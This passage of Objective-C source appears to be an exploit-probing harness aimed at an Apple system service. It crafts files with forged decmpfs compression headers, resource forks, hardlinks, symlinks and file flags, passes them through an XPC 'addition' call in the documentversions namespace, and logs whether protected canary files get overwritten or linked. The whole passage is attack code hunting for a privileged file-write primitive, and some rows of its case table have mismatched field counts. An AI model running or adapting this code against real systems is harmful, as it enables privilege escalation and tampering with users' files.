                                                    { "n2_dc_t3_ali_tmp_ro", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_diff_ro", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_noadd", YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_plain_ro", YES, NO, NO, YES, YES, YES, NO, YES, NO, YES, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_raw_ro", NO, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_zero_ro", NO, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, YES, NO, NO, NO },
                                                    { "n2_dc_t3_ali_append", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_immut", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_symdst", YES, YES, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_sym_rodir", YES, YES, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_append_post", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, YES, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_immut_post", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, YES, NO, 0, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_nodump", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_rodir_hl", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_dir_dst", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO, YES, NO },
                                                    { "n2_dc_t3_ali_16k_ro", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, 0, NO, NO, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_64k_hl2", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, YES, NO, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_ro_src", YES, NO, NO, YES, YES, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, NO, NO, NO, NO, YES },
                                                    { "n2_dc_t3_ali_hl2_tmp", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, YES, NO, NO, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_fd_tmp", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, NO, NO, YES, NO, NO, NO, NO },
                                                    { "n2_dc_t3_ali_64k_tmp", YES, NO, NO, YES, NO, NO, NO, YES, NO, NO, YES, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, NO, 0, YES, NO, NO, NO, NO, NO, NO }
                                                };
                                                NSString *docsDir = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject] ?: NSTemporaryDirectory();
                                                for (size_t ci = 0; ci < sizeof(n2uCases) / sizeof(n2uCases[0]); ci++) {
                                                    [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"xpc:rev:%s", n2uCases[ci].tag]];
                                                    NSString *uSrc = [liveStgPfx stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_src.txt", n2uCases[ci].tag]];
                                                    NSString *uAli = [liveStgPfx stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_ali.txt", n2uCases[ci].tag]];
                                                    NSString *uDst = [uSrc stringByAppendingString:@"_XXXXXX"];
                                                    NSString *roSubDir = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_rodir_%d", getpid()]];
                                                    if (n2uCases[ci].roDirCan) {
                                                        chmod(roSubDir.fileSystemRepresentation, 0755);
                                                        [[NSFileManager defaultManager] createDirectoryAtPath:roSubDir withIntermediateDirectories:YES attributes:nil error:nil];
                                                    }
                                                    NSString *uCan = n2uCases[ci].sameDirCan
                                                        ? [liveStgPfx stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_can.txt", n2uCases[ci].tag]]
                                                        : (n2uCases[ci].roDirCan
                                                            ? [roSubDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_can_%d.txt", n2uCases[ci].tag, getpid()]]
                                                            : [(n2uCases[ci].cachesCan ? cacheDir : (n2uCases[ci].docsCan ? docsDir : NSTemporaryDirectory())) stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_can_%d.txt", n2uCases[ci].tag, getpid()]]);
                                                    NSString *uCan2 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_hl2_%d.txt", n2uCases[ci].tag, getpid()]];
                                                    if (n2uCases[ci].symSrc) {
                                                        NSString *uRealSrc = [liveStgPfx stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_real_%d.txt", n2uCases[ci].tag, getpid()]];
                                                        [@"N2UF_SYM_REAL" writeToFile:uRealSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                        if (n2uCases[ci].symRealUf) {
                                                            static const uint8_t decRealZ[40] = {
                                                                'f','p','m','c', 0x03,0x00,0x00,0x00, 0x10,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                                0x78,0xda,0xf3,0x33,0x8a,0x32,0x8e,0x77,0x71,0x75,0xf6,0x0d,0x88,0xf7,0xf7,0x36,
                                                                0x34,0x34,0x03,0x00,0x26,0x82,0x04,0x67
                                                            };
                                                            truncate(uRealSrc.fileSystemRepresentation, 0);
                                                            setxattr(uRealSrc.fileSystemRepresentation, "com.apple.decmpfs", decRealZ, sizeof(decRealZ), 0, 0);
                                                            chflags(uRealSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                        }
                                                        unlink(uSrc.fileSystemRepresentation);
                                                        symlink(uRealSrc.fileSystemRepresentation, uSrc.fileSystemRepresentation);
                                                    } else {
                                                        [@"N2UF_DISK_ORIG" writeToFile:uSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                    }
                                                    if (n2uCases[ci].truncZero) {
                                                        truncate(uSrc.fileSystemRepresentation, 0);
                                                    }
                                                    if (n2uCases[ci].emptyCan) {
                                                        [@"" writeToFile:uCan atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                    } else if (n2uCases[ci].big64kCan) {
                                                        NSMutableData *d64k = [NSMutableData dataWithLength:65536];
                                                        memset(d64k.mutableBytes, 0x43, 65536);
                                                        [d64k writeToFile:uCan atomically:YES];
                                                    } else if (n2uCases[ci].big16kCan) {
                                                        NSMutableData *d16k = [NSMutableData dataWithLength:16384];
                                                        memset(d16k.mutableBytes, 0x42, 16384);
                                                        [d16k writeToFile:uCan atomically:YES];
                                                    } else if (n2uCases[ci].big4kCan) {
                                                        NSMutableData *d4k = [NSMutableData dataWithLength:4096];
                                                        memset(d4k.mutableBytes, 0x41, 4096);
                                                        [d4k writeToFile:uCan atomically:YES];
                                                    } else {
                                                        [(n2uCases[ci].bigCan ? @"CANARY_N2UF_ORIG_32_BYTES_012345" : @"CANARY_N2UF_ORIG") writeToFile:uCan atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                    }
                                                    if (n2uCases[ci].nodumpCan) {
                                                        chflags(uCan.fileSystemRepresentation, UF_NODUMP);
                                                    }
                                                    if (!n2uCases[ci].postChf && n2uCases[ci].appendCan) {
                                                        chflags(uCan.fileSystemRepresentation, UF_APPEND);
                                                    }
                                                    if (!n2uCases[ci].postChf && n2uCases[ci].immutCan) {
                                                        chflags(uCan.fileSystemRepresentation, UF_IMMUTABLE);
                                                    }
                                                    if (n2uCases[ci].dpClass > 0) {
                                                        int dpFd = open(uCan.fileSystemRepresentation, O_RDONLY);
                                                        if (dpFd >= 0) {
                                                            fcntl(dpFd, F_SETPROTECTIONCLASS, n2uCases[ci].dpClass);
                                                            close(dpFd);
                                                        }
                                                    }
                                                    if (n2uCases[ci].canXa) {
                                                        const char *cv = "KP5_CAN_XA";
                                                        setxattr(uCan.fileSystemRepresentation, "user.kp5_can", cv, strlen(cv), 0, 0);
                                                    }
                                                    if (n2uCases[ci].hl2Can) {
                                                        unlink(uCan2.fileSystemRepresentation);
                                                        link(uCan.fileSystemRepresentation, uCan2.fileSystemRepresentation);
                                                    }
                                                    int selfTruncErr = -1;
                                                    if (n2uCases[ci].canUf) {
                                                        static const uint8_t canDec[22] = { 'f','p','m','c', 0x03,0,0,0, 0x05,0,0,0, 0,0,0,0, 0xff,'C','A','N','_','U' };
                                                        setxattr(uCan.fileSystemRepresentation, "com.apple.decmpfs", canDec, sizeof(canDec), 0, 0);
                                                        chflags(uCan.fileSystemRepresentation, UF_COMPRESSED);
                                                    }
                                                    if (n2uCases[ci].mode0Can) {
                                                        chmod(uCan.fileSystemRepresentation, 0000);
                                                        errno = 0;
                                                        int tFd = open(uCan.fileSystemRepresentation, O_WRONLY | O_TRUNC);
                                                        selfTruncErr = (tFd >= 0) ? 0 : errno;
                                                        if (tFd >= 0) close(tFd);
                                                    } else if (n2uCases[ci].roCan) {
                                                        chmod(uCan.fileSystemRepresentation, 0444);
                                                        errno = 0;
                                                        int tFd = open(uCan.fileSystemRepresentation, O_WRONLY | O_TRUNC);
                                                        selfTruncErr = (tFd >= 0) ? 0 : errno;
                                                        if (tFd >= 0) close(tFd);
                                                    }
                                                    if (n2uCases[ci].roDirCan) {
                                                        chmod(roSubDir.fileSystemRepresentation, 0555);
                                                    }
                                                    struct stat preCanSt = {0};
                                                    stat(uCan.fileSystemRepresentation, &preCanSt);
                                                    unlink(uAli.fileSystemRepresentation);
                                                    rmdir(uDst.fileSystemRepresentation);
                                                    unlink(uDst.fileSystemRepresentation);
                                                    int aliRc = n2uCases[ci].noAli ? 0 : link(uSrc.fileSystemRepresentation, uAli.fileSystemRepresentation);
                                                    int dstRc = -1;
                                                    if (n2uCases[ci].preLinkDst) {
                                                        dstRc = n2uCases[ci].dirDst
                                                            ? mkdir(uDst.fileSystemRepresentation, 0755)
                                                            : (n2uCases[ci].symDst
                                                                ? symlink(uCan.fileSystemRepresentation, uDst.fileSystemRepresentation)
                                                                : link(uCan.fileSystemRepresentation, uDst.fileSystemRepresentation));
                                                    }
                                                    if (n2uCases[ci].postChf && n2uCases[ci].appendCan) {
                                                        chflags(uCan.fileSystemRepresentation, UF_APPEND);
                                                    }
                                                    if (n2uCases[ci].postChf && n2uCases[ci].immutCan) {
                                                        chflags(uCan.fileSystemRepresentation, UF_IMMUTABLE);
                                                    }
                                                    int xaRc = -1, chfRc = -1;
                                                    if (n2uCases[ci].plainXa) {
                                                        const char *teStg = "utf-8;134217984";
                                                        xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.TextEncoding", teStg, strlen(teStg), 0, 0);
                                                    } else if (!n2uCases[ci].noDecmp) {
                                                        if (n2uCases[ci].useT4) {
                                                            static const uint8_t decT4[16] = {
                                                                'f','p','m','c', 0x04,0x00,0x00,0x00, 0x10,0x00,0x00,0x00, 0x00,0x00,0x00,0x00
                                                            };
                                                            if (strcmp(n2uCases[ci].tag, "n2_dc_t4_valid_ro") == 0 || strcmp(n2uCases[ci].tag, "n2_dc_t4_valid_rw") == 0) {
                                                                uint8_t rawT4[4096];
                                                                for (size_t ri = 0; ri < sizeof(rawT4); ri++) rawT4[ri] = (uint8_t)(0x41 + (ri & 0x1f));
                                                                uint64_t claimT4 = (uint64_t)sizeof(rawT4);
                                                                uint8_t decT4Valid[16] = { 'f','p','m','c', 0x04,0x00,0x00,0x00, 0,0,0,0, 0,0,0,0 };
                                                                memcpy(decT4Valid + 8, &claimT4, 8);
                                                                uLongf cmpT4Len = compressBound((uLong)sizeof(rawT4));
                                                                uint8_t *cmpT4 = (uint8_t *)malloc(cmpT4Len);
                                                                if (cmpT4 && compress2(cmpT4, &cmpT4Len, rawT4, sizeof(rawT4), Z_BEST_COMPRESSION) == Z_OK) {
                                                                    uint32_t cLen = (uint32_t)cmpT4Len;
                                                                    uint32_t dRecLen = 12U + cLen;
                                                                    uint32_t dTotLen = 4U + dRecLen;
                                                                    size_t mOff = 256 + dTotLen;
                                                                    size_t rSz = mOff + 50;
                                                                    uint8_t *rBuf = (uint8_t *)calloc(1, rSz);
                                                                    if (rBuf) {
                                                                        uint32_t dOffBE = htonl(256), mOffBE = htonl((uint32_t)mOff);
                                                                        uint32_t dLenBE = htonl(dTotLen), mLenBE = htonl(50);
                                                                        memcpy(rBuf + 0, &dOffBE, 4); memcpy(rBuf + 4, &mOffBE, 4);
                                                                        memcpy(rBuf + 8, &dLenBE, 4); memcpy(rBuf + 12, &mLenBE, 4);
                                                                        uint32_t recBE = htonl(dRecLen);
                                                                        memcpy(rBuf + 256, &recBE, 4);
                                                                        uint32_t nBlkLE = 1, oLE = 12, lLE = cLen;
                                                                        memcpy(rBuf + 260, &nBlkLE, 4);
                                                                        memcpy(rBuf + 264, &oLE, 4);
                                                                        memcpy(rBuf + 268, &lLE, 4);
                                                                        memcpy(rBuf + 272, cmpT4, cLen);
                                                                        uint8_t *rm = rBuf + mOff;
                                                                        memcpy(rm, rBuf, 16);
                                                                        uint16_t tOffBE = htons(28), nOffBE = htons(50), z16 = 0;
                                                                        uint16_t rOffBE = htons(10), rIdBE = htons(1), noNmBE = htons(0xffff);
                                                                        memcpy(rm + 24, &tOffBE, 2); memcpy(rm + 26, &nOffBE, 2);
                                                                        memcpy(rm + 28, &z16, 2); memcpy(rm + 30, "cmpf", 4);
                                                                        memcpy(rm + 34, &z16, 2); memcpy(rm + 36, &rOffBE, 2);
                                                                        memcpy(rm + 38, &rIdBE, 2); memcpy(rm + 40, &noNmBE, 2);
                                                                        xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decT4Valid, sizeof(decT4Valid), 0, 0);
                                                                        setxattr(uSrc.fileSystemRepresentation, "com.apple.ResourceFork", rBuf, rSz, 0, 0);
                                                                        free(rBuf);
                                                                    }
                                                                }
                                                                if (cmpT4) free(cmpT4);
                                                            } else {
                                                                static const uint8_t rsrcT4[16] = { 0 };
                                                                xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decT4, sizeof(decT4), 0, 0);
                                                                setxattr(uSrc.fileSystemRepresentation, "com.apple.ResourceFork", rsrcT4, sizeof(rsrcT4), 0, 0);
                                                            }
                                                            if (!n2uCases[ci].skipChf) chfRc = chflags(uSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                        } else if (!n2uCases[ci].useZlib) {
                                                            if (n2uCases[ci].zeroClaim) {
                                                                static const uint8_t decZero[17] = {
                                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x00,0x00,0x00,0x00, 0x00,0x00,0x00,0x00, 0xff
                                                                };
                                                                xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decZero, sizeof(decZero), 0, 0);
                                                            } else if (n2uCases[ci].bigRaw) {
                                                                uint8_t decBig[145] = {
                                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x80,0x00,0x00,0x00, 0x00,0x00,0x00,0x00, 0xff
                                                                };
                                                                memset(decBig + 17, 0x42, 128);
                                                                xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decBig, sizeof(decBig), 0, 0);
                                                            } else {
                                                                static const uint8_t decRaw[36] = {
                                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x13,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                                    0xff,'N','2','U','F','_','D','E','C','M','P','_','V','1','1','6','_','O','K','!'
                                                                };
                                                                xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decRaw, sizeof(decRaw), 0, 0);
                                                            }
                                                            if (n2uCases[ci].truncZero && !n2uCases[ci].skipChf) chfRc = chflags(uSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                        } else if (n2uCases[ci].badZlib) {
                                                            static const uint8_t decBadZlib[24] = {
                                                                'f','p','m','c', 0x03,0x00,0x00,0x00, 0x10,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                                0x78,0xda,0x00,0x00,0xff,0xff,0x00,0x00
                                                            };
                                                            xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decBadZlib, sizeof(decBadZlib), 0, 0);
                                                            if (!n2uCases[ci].skipChf) chfRc = chflags(uSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                        } else {
                                                            static const uint8_t decZlib[40] = {
                                                                'f','p','m','c', 0x03,0x00,0x00,0x00, 0x10,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                                0x78,0xda,0xf3,0x33,0x8a,0x32,0x8e,0x77,0x71,0x75,0xf6,0x0d,0x88,0xf7,0xf7,0x36,
                                                                0x34,0x34,0x03,0x00,0x26,0x82,0x04,0x67
                                                            };
                                                            xaRc = setxattr(uSrc.fileSystemRepresentation, "com.apple.decmpfs", decZlib, sizeof(decZlib), 0, 0);
                                                            if (n2uCases[ci].extraXa) {
                                                                const char *exVal = "KP5_XATTR_VAL";
                                                                setxattr(uSrc.fileSystemRepresentation, "user.kp5_test", exVal, strlen(exVal), 0, 0);
                                                            }
                                                            if (!n2uCases[ci].skipChf) chfRc = chflags(uSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                        }
                                                    } else if (n2uCases[ci].extraXa) {
                                                        const char *exVal = "KP5_XATTR_ONLY";
                                                        xaRc = setxattr(uSrc.fileSystemRepresentation, "user.kp5_test", exVal, strlen(exVal), 0, 0);
                                                    } else if (n2uCases[ci].forceChf && !n2uCases[ci].skipChf) {
                                                        chfRc = chflags(uSrc.fileSystemRepresentation, UF_COMPRESSED);
                                                    }
                                                    if (n2uCases[ci].roSrc) {
                                                        chmod(uSrc.fileSystemRepresentation, 0444);
                                                    }
                                                    __block int uOk = 0; __block NSString *uErr = @"none"; __block NSString *uAddPath = @"nil";
                                                    int heldCanFd = n2uCases[ci].keepCanFd
                                                        ? open(uCan.fileSystemRepresentation, O_RDONLY)
                                                        : (n2uCases[ci].keepCanRwFlock ? open(uCan.fileSystemRepresentation, O_RDWR) : -1);
                                                    if (n2uCases[ci].keepCanRwFlock && heldCanFd >= 0) {
                                                        flock(heldCanFd, LOCK_EX | LOCK_NB);
                                                    }
                                                    errno = 0;
                                                    int uFd = open(uSrc.fileSystemRepresentation, O_RDONLY);
                                                    int uOpenErr = (uFd >= 0) ? 0 : errno;
                                                    if (uFd >= 0) {
                                                        NSFileHandle *uFh = [[NSFileHandle alloc] initWithFileDescriptor:uFd closeOnDealloc:YES];
                                                        dispatch_semaphore_t uSem = dispatch_semaphore_create(0);
                                                        id pU = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { uErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(uSem); }];
                                                        NSDictionary *uInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_%s_%d", n2uCases[ci].tag, getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                        ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                            pU, crAddSel, (int64_t)testRemoteId, uFh, uInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                                (void)cd1; (void)cd2;
                                                                uOk = (info != nil && !e) ? 1 : 0;
                                                                if ([info[@"u"] isKindOfClass:[NSURL class]]) uAddPath = [(NSURL *)info[@"u"] path] ?: @"nil";
                                                                if (e) uErr = e.localizedDescription ?: @"err";
                                                                dispatch_semaphore_signal(uSem);
                                                            });
                                                        dispatch_semaphore_wait(uSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                        [uFh closeFile];
                                                    } else {
                                                        uErr = [NSString stringWithFormat:@"open_errno_%d", uOpenErr];
                                                    }
                                                    struct stat uSt = {0}, dstSt = {0}, addSt = {0};
                                                    int canStRc = stat(uCan.fileSystemRepresentation, &uSt);
                                                    int dstLs = lstat(uDst.fileSystemRepresentation, &dstSt);
                                                    int sameIno = (canStRc == 0 && dstLs == 0 && uSt.st_ino == dstSt.st_ino) ? 1 : 0;
                                                    int addLs = (![uAddPath isEqualToString:@"nil"]) ? lstat(uAddPath.fileSystemRepresentation, &addSt) : -1;
                                                    ssize_t canXaSz = listxattr(uCan.fileSystemRepresentation, NULL, 0, XATTR_NOFOLLOW);
                                                    NSMutableArray<NSString *> *canXaNames = [NSMutableArray array];
                                                    if (canXaSz > 0 && canXaSz <= 1024) {
                                                        char xaList[1024] = {0};
                                                        ssize_t gotXa = listxattr(uCan.fileSystemRepresentation, xaList, sizeof(xaList), XATTR_NOFOLLOW);
                                                        for (ssize_t xi = 0; xi < gotXa; ) {
                                                            size_t nlen = strnlen(xaList + xi, (size_t)(gotXa - xi));
                                                            if (nlen == 0) break;
                                                            [canXaNames addObject:[NSString stringWithUTF8String:xaList + xi]];
                                                            xi += (ssize_t)nlen + 1;
                                                        }
                                                    }
                                                    int canSameIno = (canStRc == 0 && preCanSt.st_ino != 0 && uSt.st_ino == preCanSt.st_ino) ? 1 : 0;
                                                    int addRdRc = -1;
                                                    uint8_t addB0 = 0;
                                                    if (addLs == 0) {
                                                        int afd = open(uAddPath.fileSystemRepresentation, O_RDONLY);
                                                        if (afd >= 0) {
                                                            ssize_t ard = pread(afd, &addB0, 1, 0);
                                                            addRdRc = (int)ard;
                                                            close(afd);
                                                        }
                                                    }
                                                    int canRdRc = -1;
                                                    uint8_t canB0 = 0;
                                                    {
                                                        int cfd = open(uCan.fileSystemRepresentation, O_RDONLY);
                                                        if (cfd >= 0) {
                                                            ssize_t crd = pread(cfd, &canB0, 1, 0);
                                                            canRdRc = (int)crd;
                                                            close(cfd);
                                                        }
                                                    }
                                                    struct stat hl2St = {0};
                                                    int hl2Ls = n2uCases[ci].hl2Can ? lstat(uCan2.fileSystemRepresentation, &hl2St) : -1;
                                                    if (heldCanFd >= 0) {
                                                        struct stat heldSt = {0};
                                                        int heldFst = fstat(heldCanFd, &heldSt);
                                                        uint8_t heldB = 0;
                                                        ssize_t heldRd = pread(heldCanFd, &heldB, 1, 0);
                                                        hl2Ls = (heldFst == 0) ? (int)heldSt.st_size : -1;
                                                        hl2St.st_size = (off_t)heldRd;
                                                        close(heldCanFd);
                                                    }
                                                    NSString *uBody = [NSString stringWithContentsOfFile:uCan encoding:NSUTF8StringEncoding error:nil];
                                                    [cfWriteHits addObject:[NSString stringWithFormat:@"%s=(a=%d,d=%d,xa=%d,cf=%d,ok=%d,e=%@,uid=%d,sz=%lld,blk=%lld,nl=%u,m=0%o,cfl=0x%x,cIno=%d,se=%d,cxa=%zd:[%@],dls=%d:%d:%lld:0%o,als=%d:%lld:0x%x:rd=%d:0x%02x,crd=%d:0x%02x,hl2=%d:%lld,add=%@,b=%@)",
                                                                            n2uCases[ci].tag, aliRc, dstRc, xaRc, chfRc, uOk, uErr,
                                                                            (int)uSt.st_uid, (long long)uSt.st_size, (long long)uSt.st_blocks, (unsigned)uSt.st_nlink, (unsigned)(uSt.st_mode & 0777),
                                                                            (unsigned)uSt.st_flags, canSameIno, selfTruncErr, canXaSz, [canXaNames componentsJoinedByString:@","],
                                                                            dstLs, sameIno, (long long)dstSt.st_size, (unsigned)(dstSt.st_mode & 0777),
                                                                            addLs, (long long)addSt.st_size, (unsigned)addSt.st_flags, addRdRc, addB0, canRdRc, canB0, hl2Ls, (long long)hl2St.st_size, uAddPath, uBody ?: @"nil"]];
                                                    if (n2uCases[ci].twoAdd) {
                                                        int uFd2 = open(uSrc.fileSystemRepresentation, O_RDONLY);
                                                        if (uFd2 >= 0) {
                                                            NSFileHandle *uFh2 = [[NSFileHandle alloc] initWithFileDescriptor:uFd2 closeOnDealloc:YES];
                                                            dispatch_semaphore_t uSem2 = dispatch_semaphore_create(0);
                                                            id pU2 = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { (void)err; dispatch_semaphore_signal(uSem2); }];
                                                            NSDictionary *uInfo2 = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_%s_b_%d", n2uCases[ci].tag, getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                            ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                                pU2, crAddSel, (int64_t)testRemoteId, uFh2, uInfo2, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                                    (void)info; (void)cd1; (void)cd2; (void)e;
                                                                    dispatch_semaphore_signal(uSem2);
                                                                });
                                                            dispatch_semaphore_wait(uSem2, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                            [uFh2 closeFile];
                                                        }
                                                    }
                                                    if (n2uCases[ci].roDirCan) {
                                                        chmod(roSubDir.fileSystemRepresentation, 0755);
                                                    }
                                                    if (n2uCases[ci].canUf || n2uCases[ci].nodumpCan || n2uCases[ci].appendCan || n2uCases[ci].immutCan) {
                                                        chflags(uCan.fileSystemRepresentation, 0);
                                                    }
                                                    if (n2uCases[ci].roCan || n2uCases[ci].mode0Can) {
                                                        chmod(uCan.fileSystemRepresentation, 0644);
                                                    }
                                                    chflags(uSrc.fileSystemRepresentation, 0);
                                                    if (n2uCases[ci].roSrc) {
                                                        chmod(uSrc.fileSystemRepresentation, 0644);
                                                    }
                                                    unlink(uSrc.fileSystemRepresentation);
                                                    if (n2uCases[ci].symSrc) {
                                                        NSString *uRealSrc = [liveStgPfx stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_%s_real_%d.txt", n2uCases[ci].tag, getpid()]];
                                                        chflags(uRealSrc.fileSystemRepresentation, 0);
                                                        unlink(uRealSrc.fileSystemRepresentation);
                                                    }
                                                    unlink(uAli.fileSystemRepresentation);
                                                    rmdir(uDst.fileSystemRepresentation);
                                                    unlink(uDst.fileSystemRepresentation);
                                                    unlink(uCan.fileSystemRepresentation);
                                                    if (n2uCases[ci].hl2Can) unlink(uCan2.fileSystemRepresentation);
                                                    if (n2uCases[ci].roDirCan) rmdir(roSubDir.fileSystemRepresentation);
                                                }
                                            }
                                            [report appendFormat:@"  GS copyfileWrite(112487): [%@]\n", [cfWriteHits componentsJoinedByString:@" | "]];

                                            unlink(aclSrc.fileSystemRepresentation);
                                            unlink(aclStolen.fileSystemRepresentation);
                                            unlink(aclTmp.fileSystemRepresentation);
                                            unlink(copySrc.fileSystemRepresentation);
                                            unlink(copySrcLnk.fileSystemRepresentation);
                                            unlink(copyDst1.fileSystemRepresentation);
                                            unlink(copyDst2.fileSystemRepresentation);
